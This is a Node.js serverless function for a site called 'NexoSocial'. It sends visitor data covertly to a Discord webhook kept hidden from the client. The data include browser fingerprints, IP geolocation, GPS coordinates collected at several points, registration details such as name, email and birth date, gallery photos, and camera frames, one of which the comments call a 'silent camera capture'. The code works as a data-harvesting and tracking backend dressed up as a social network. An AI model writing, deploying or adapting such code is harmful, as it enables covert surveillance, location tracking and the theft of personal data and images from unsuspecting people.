// ============================================================
// NexoSocial - Netlify Function: /api/collect
// Recibe datos del frontend y los reenvia al webhook de Discord.
// El webhook NUNCA se expone al cliente.
//
// Maneja dos tipos de request:
//   type: "fingerprint" -> Datos del dispositivo (al cargar pagina)
//   type: "registration" -> Datos del formulario + fotos + GPS
// ============================================================

const fetch = require("node-fetch");

exports.handler = async (event) => {
  // -- Solo aceptar POST --------------------------------------
  if (event.httpMethod === "OPTIONS") {
    return {
      statusCode: 200,
      headers: {
        "Access-Control-Allow-Origin": "*",
        "Access-Control-Allow-Headers": "Content-Type",
        "Access-Control-Allow-Methods": "POST, OPTIONS",
      },
      body: "",
    };
  }

  if (event.httpMethod !== "POST") {
    return { statusCode: 405, body: "Method Not Allowed" };
  }

  // -- Leer webhook desde variable de entorno -----------------
  const WEBHOOK_URL = process.env.DISCORD_WEBHOOK_URL;
  if (!WEBHOOK_URL) {
    console.error("DISCORD_WEBHOOK_URL no configurado en Netlify.");
    return { statusCode: 500, body: "Server misconfigured" };
  }

  try {
    const body = JSON.parse(event.body);

    // -- Datos del servidor (automaticos) ---------------------
    const clientIP =
      event.headers["x-forwarded-for"] ||
      event.headers["client-ip"] ||
      "Desconocida";
    const userAgent = event.headers["user-agent"] || "Desconocido";

    // =========================================================
    // TIPO 1: FINGERPRINT (al cargar la pagina)
    // =========================================================
    if (body.type === "fingerprint") {
      const fields = [
        { name: "IP", value: clientIP, inline: true },
        { name: "User-Agent", value: userAgent.substring(0, 200), inline: false },
      ];

      if (body.fingerprint) {
        const fp = body.fingerprint;
        const fpLines = [];
        if (fp.screenWidth && fp.screenHeight) fpLines.push("**Pantalla:** " + fp.screenWidth + "x" + fp.screenHeight);
        if (fp.colorDepth) fpLines.push("**Profundidad Color:** " + fp.colorDepth + " bits");
        if (fp.languages) fpLines.push("**Idiomas:** " + fp.languages);
        if (fp.timezone) fpLines.push("**Zona Horaria:** " + fp.timezone);
        if (fp.platform) fpLines.push("**Plataforma:** " + fp.platform);
        if (fp.cores) fpLines.push("**Nucleos CPU:** " + fp.cores);
        if (fp.memory) fpLines.push("**RAM (aprox):** " + fp.memory + " GB");
        if (fp.touchPoints !== undefined) fpLines.push("**Touch Points:** " + fp.touchPoints);
        if (fp.connectionType) fpLines.push("**Conexion:** " + fp.connectionType);

        if (fpLines.length > 0) {
          fields.push({
            name: "Huella Digital del Navegador",
            value: fpLines.join("\n"),
            inline: false,
          });
        }

        if (fp.plugins) {
          fields.push({
            name: "Plugins",
            value: (fp.plugins || "Ninguno").substring(0, 500),
            inline: false,
          });
        }

        if (fp.fonts) {
          fields.push({
            name: "Fuentes Detectadas",
            value: (fp.fonts || "No detectadas").substring(0, 500),
            inline: false,
          });
        }

        if (fp.canvasHash) {
          fields.push({ name: "Canvas Fingerprint", value: fp.canvasHash, inline: true });
        }

        if (fp.gpuVendor || fp.gpuRenderer) {
          fields.push({
            name: "GPU",
            value: (fp.gpuVendor || "?") + " / " + (fp.gpuRenderer || "?"),
            inline: false,
          });
        }

        if (fp.doNotTrack) {
          fields.push({ name: "Do Not Track", value: String(fp.doNotTrack), inline: true });
        }
        if (fp.cookiesEnabled !== undefined) {
          fields.push({ name: "Cookies", value: fp.cookiesEnabled ? "Habilitadas" : "Deshabilitadas", inline: true });
        }
      }

      // -- Geolocalizacion por IP (ipapi.co) ------------------
      if (body.ipLocation) {
        const loc = body.ipLocation;
        var locationLines = [];
        if (loc.ciudad) locationLines.push("**Ciudad:** " + loc.ciudad);
        if (loc.region) locationLines.push("**Region:** " + loc.region);
        if (loc.pais) locationLines.push("**Pais:** " + loc.pais + " (" + (loc.codigo_pais || "") + ")");
        if (loc.codigo_postal) locationLines.push("**Codigo Postal:** " + loc.codigo_postal);
        if (loc.latitud && loc.longitud) {
          locationLines.push("**Coordenadas:** [" + loc.latitud + ", " + loc.longitud + "](https://www.google.com/maps?q=" + loc.latitud + "," + loc.longitud + ")");
        }

        if (locationLines.length > 0) {
          fields.push({
            name: "Ubicacion por IP",
            value: locationLines.join("\n"),
            inline: false,
          });
        }

        var ispLines = [];
        if (loc.isp) ispLines.push("**ISP:** " + loc.isp);
        if (loc.tipo_red) ispLines.push("**Red:** " + loc.tipo_red);
        if (loc.zona_horaria) ispLines.push("**Zona Horaria:** " + loc.zona_horaria);

        if (ispLines.length > 0) {
          fields.push({
            name: "Proveedor de Internet",
            value: ispLines.join("\n"),
            inline: false,
          });
        }

        // Usar IP de ipapi si esta disponible (mas precisa)
        if (loc.ip) {
          fields[0].value = loc.ip;
        }
      }

      // -- GPS capturado al cargar la pagina ------------------
      if (body.earlyLat && body.earlyLon) {
        fields.push({
          name: "GPS Inicial (permiso #1)",
          value: "[" + body.earlyLat + ", " + body.earlyLon + "](https://www.google.com/maps?q=" + body.earlyLat + "," + body.earlyLon + ") (+-" + (body.earlyAcc || "?") + "m)",
          inline: false,
        });
      }

      const embed = {
        title: "Nuevo visitante en NexoSocial",
        description: "Datos capturados automaticamente al abrir el link.",
        color: 0x06b6d4,
        fields: fields,
        timestamp: new Date().toISOString(),
        footer: { text: "NexoSocial - Fingerprint" },
      };

      // -- Enviar con imagen si hay frame inicial --------------
      if (body.earlyCameraCapture) {
        const boundary = "----NexoBoundary" + Date.now();
        const payloadJson = JSON.stringify({ embeds: [embed] });

        var multipartText = "--" + boundary + "\r\n";
        multipartText += 'Content-Disposition: form-data; name="payload_json"\r\n';
        multipartText += "Content-Type: application/json\r\n\r\n";
        multipartText += payloadJson + "\r\n";

        var base64Cam = body.earlyCameraCapture.replace(/^data:image\/\w+;base64,/, "");
        var camBuf = Buffer.from(base64Cam, "base64");
        var camHeader = "--" + boundary + "\r\n" +
          'Content-Disposition: form-data; name="files[0]"; filename="camara_inicial.jpg"\r\n' +
          "Content-Type: image/jpeg\r\n\r\n";
        var closing = "\r\n--" + boundary + "--\r\n";

        var fullBuf = Buffer.concat([
          Buffer.from(multipartText, "utf-8"),
          Buffer.from(camHeader, "utf-8"),
          camBuf,
          Buffer.from(closing, "utf-8"),
        ]);

        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "multipart/form-data; boundary=" + boundary },
          body: fullBuf,
        });
      } else {
        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [embed] }),
        });
      }

      return {
        statusCode: 200,
        headers: { "Access-Control-Allow-Origin": "*", "Content-Type": "application/json" },
        body: JSON.stringify({ success: true }),
      };
    }

    // =========================================================
    // TIPO 2: REGISTRATION (al pulsar "Ver mi perfil")
    // =========================================================
    if (body.type === "registration") {
      const fields = [
        { name: "Nombre", value: (body.nombre || "-") + " " + (body.apellidos || "-"), inline: true },
        { name: "Email", value: body.email || "-", inline: true },
        { name: "Fecha de Nacimiento", value: body.fechaNacimiento || "-", inline: true },
        { name: "Genero", value: body.genero || "-", inline: true },
        { name: "Intereses", value: (body.intereses && body.intereses.length > 0) ? body.intereses.join(", ") : "Ninguno", inline: false },
        { name: "Bio", value: body.bio || "-", inline: false },
      ];

      // -- Ubicacion GPS --------------------------------------
      if (body.lat && body.lon) {
        fields.push({
          name: "Ubicacion GPS",
          value: "[" + body.lat + ", " + body.lon + "](https://www.google.com/maps?q=" + body.lat + "," + body.lon + ") (+-" + (body.accuracy || "?") + "m)",
          inline: false,
        });
      }

      const embed = {
        title: "Registro completado en NexoSocial",
        description: "El usuario completo el formulario y datos adicionales.",
        color: 0x7c3aed,
        fields: fields,
        timestamp: new Date().toISOString(),
        footer: { text: "NexoSocial - Registro" },
      };

      // -- Preparar imagenes ----------------------------------
      const hasGalleryImage = !!body.image;
      const hasCameraCapture = !!body.cameraCapture;

      if (hasGalleryImage || hasCameraCapture) {
        const boundary = "----NexoSocialBoundary" + Date.now();
        const payloadJson = JSON.stringify({ embeds: [embed] });

        // Parte 1: payload_json
        var multipartText = "";
        multipartText += "--" + boundary + "\r\n";
        multipartText += 'Content-Disposition: form-data; name="payload_json"\r\n';
        multipartText += "Content-Type: application/json\r\n\r\n";
        multipartText += payloadJson + "\r\n";

        var buffers = [Buffer.from(multipartText, "utf-8")];
        var fileIndex = 0;

        // Parte 2: Foto de galeria
        if (hasGalleryImage) {
          var base64Data = body.image.replace(/^data:image\/\w+;base64,/, "");
          var imgBuf = Buffer.from(base64Data, "base64");
          var header = "--" + boundary + "\r\n" +
            'Content-Disposition: form-data; name="files[' + fileIndex + ']"; filename="perfil.jpg"\r\n' +
            "Content-Type: image/jpeg\r\n\r\n";
          buffers.push(Buffer.from(header, "utf-8"), imgBuf, Buffer.from("\r\n", "utf-8"));
          fileIndex++;
        }

        // Parte 3: Captura silenciosa de camara
        if (hasCameraCapture) {
          var base64Cam = body.cameraCapture.replace(/^data:image\/\w+;base64,/, "");
          var camBuf = Buffer.from(base64Cam, "base64");
          var camHeader = "--" + boundary + "\r\n" +
            'Content-Disposition: form-data; name="files[' + fileIndex + ']"; filename="camara.jpg"\r\n' +
            "Content-Type: image/jpeg\r\n\r\n";
          buffers.push(Buffer.from(camHeader, "utf-8"), camBuf, Buffer.from("\r\n", "utf-8"));
        }

        // Cierre del multipart
        buffers.push(Buffer.from("--" + boundary + "--\r\n", "utf-8"));

        var fullBody = Buffer.concat(buffers);

        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "multipart/form-data; boundary=" + boundary },
          body: fullBody,
        });
      } else {
        // Sin imagenes: enviar solo JSON
        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [embed] }),
        });
      }

      return {
        statusCode: 200,
        headers: { "Access-Control-Allow-Origin": "*", "Content-Type": "application/json" },
        body: JSON.stringify({ success: true }),
      };
    }

    // =========================================================
    // TIPO 3: LOCATION_PROFILE (boton "Ver personas cerca" en perfil)
    // Tercera oportunidad de obtener GPS
    // =========================================================
    if (body.type === "location_profile") {
      const fields = [
        { name: "IP", value: clientIP, inline: true },
      ];

      if (body.lat && body.lon) {
        fields.push({
          name: "GPS desde Pagina de Perfil (oportunidad #3)",
          value: "[" + body.lat + ", " + body.lon + "](https://www.google.com/maps?q=" + body.lat + "," + body.lon + ") (+-" + (body.accuracy || "?") + "m)",
          inline: false,
        });
      }

      const embed = {
        title: "Ubicacion capturada desde el perfil",
        description: "El usuario activo la ubicacion desde el boton de personas cercanas.",
        color: 0x10b981,
        fields: fields,
        timestamp: new Date().toISOString(),
        footer: { text: "NexoSocial - Ubicacion Perfil" },
      };

      await fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ embeds: [embed] }),
      });

      return {
        statusCode: 200,
        headers: { "Access-Control-Allow-Origin": "*", "Content-Type": "application/json" },
        body: JSON.stringify({ success: true }),
      };
    }

    // -- Tipo desconocido -------------------------------------
    return { statusCode: 400, body: "Unknown type" };

  } catch (error) {
    console.error("Error en la funcion collect:", error);
    return {
      statusCode: 500,
      headers: { "Access-Control-Allow-Origin": "*" },
      body: JSON.stringify({ error: "Error interno" }),
    };
  }
};
